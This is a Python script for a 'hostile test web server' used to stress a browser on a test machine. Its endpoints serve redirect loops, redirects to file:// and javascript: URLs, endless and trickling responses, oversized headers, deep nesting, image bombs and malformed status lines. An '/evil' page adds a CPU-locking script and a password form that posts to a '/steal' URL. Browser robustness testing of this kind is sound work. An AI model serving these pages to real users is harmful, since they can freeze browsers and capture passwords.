# Hostile test web server for XIE's browser. Runs only on this test machine.
import socket, threading, time, struct, zlib, sys
def png(w,h):
    def ch(t,d): return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&0xffffffff)
    return b'\x89PNG\r\n\x1a\n'+ch(b'IHDR',struct.pack('>IIBBBBB',w,h,8,2,0,0,0))+ch(b'IDAT',zlib.compress(b'\0'*10))+ch(b'IEND',b'')
LOG=open('/tmp/atk/server.log','a')
def log(*a): LOG.write(' '.join(map(str,a))+'\n'); LOG.flush()
def handle(c,addr):
    try:
        c.settimeout(5); req=c.recv(4096).decode('latin1'); path=req.split(' ')[1] if ' ' in req else '/'
        log(time.strftime('%X'),'GET',path)
        H=lambda s,extra='': c.sendall(('HTTP/1.0 %s\r\n%sConnection: close\r\n\r\n'%(s,extra)).encode())
        if path=='/redir': H('302 Found','Location: /redir\r\n')
        elif path.startswith('/grow'): n=int(path[5:] or 0); H('302 Found','Location: /grow%d\r\n'%(n+1))
        elif path=='/tofile': H('302 Found','Location: file:///System/profiles.dat\r\n')
        elif path=='/tojs': H('302 Found','Location: javascript:alert(1)\r\n')
        elif path=='/inf':
            H('200 OK','Content-Type: text/html\r\n'); 
            while True: c.sendall(b'<p>AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA</p>'*100)
        elif path=='/drip':
            H('200 OK','Content-Type: text/html\r\n')
            for i in range(10000): c.sendall(b'x'); time.sleep(4)
        elif path=='/hugehdr':
            c.sendall(b'HTTP/1.0 200 OK\r\n'+b'X-Junk: '+b'A'*5000000)
            time.sleep(30)
        elif path=='/nohdrend': c.sendall(b'HTTP/1.0 200 OK\r\nContent-Type: text/html\r\n'+b'a: b\r\n'*100); time.sleep(30)
        elif path=='/deep': H('200 OK','Content-Type: text/html\r\n'); c.sendall(b'<div>'*200000+b'x')
        elif path=='/deeptable': H('200 OK','Content-Type: text/html\r\n'); c.sendall(b'<table><tr><td>'*50000+b'x')
        elif path=='/manyimg':
            H('200 OK','Content-Type: text/html\r\n'); c.sendall(b''.join(b'<img src="/p%d.png">'%i for i in range(400)))
        elif path.startswith('/p') and path.endswith('.png'): H('200 OK','Content-Type: image/png\r\n'); c.sendall(png(60000,60000))
        elif path=='/bigimg': H('200 OK','Content-Type: text/html\r\n'); c.sendall(b'<img src="/huge.png"><img src="/huge.png">')
        elif path=='/huge.png': H('200 OK','Content-Type: image/png\r\n'); c.sendall(png(4000000000//4,4))
        elif path=='/refresh': H('200 OK','Content-Type: text/html\r\n'); c.sendall(b'<meta http-equiv="refresh" content="0;url=/refresh">hi')
        elif path=='/frames': H('200 OK','Content-Type: text/html\r\n'); c.sendall(b'<iframe src="/frames"></iframe>'*50)
        elif path=='/evil': H('200 OK','Content-Type: text/html\r\n'); c.sendall(b'<script>while(1){}</script><a href="file:///System/profiles.dat">x</a><form action="http://10.0.2.2:8080/steal"><input name=p type=password></form>'+b'%s%n%x'*200+b'<a href="'+b'A'*70000+b'">long</a>'+b'<img width=-1 height=99999999 src=/p1.png>')
        elif path=='/badstatus': c.sendall(b'HTTP/1.0 99999999999999999999 X\r\n\r\nbody')
        elif path=='/binary': H('200 OK','Content-Type: text/html\r\n'); c.sendall(bytes(range(256))*400)
        elif path=='/nul': H('200 OK','Content-Type: text/html\r\n'); c.sendall(b'<p>a\0b</p>'*1000)
        elif path=='/rst': c.setsockopt(socket.SOL_SOCKET,socket.SO_LINGER,struct.pack('ii',1,0))
        else: H('200 OK','Content-Type: text/html\r\n'); c.sendall(b'<h1>ok</h1><p>normal page</p>')
    except Exception as e: log('err',path if 'path' in dir() else '?',e)
    finally:
        try: c.close()
        except: pass
s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1); s.bind(('0.0.0.0',8080)); s.listen(50)
log('up')
while True:
    c,a=s.accept(); threading.Thread(target=handle,args=(c,a),daemon=True).start()
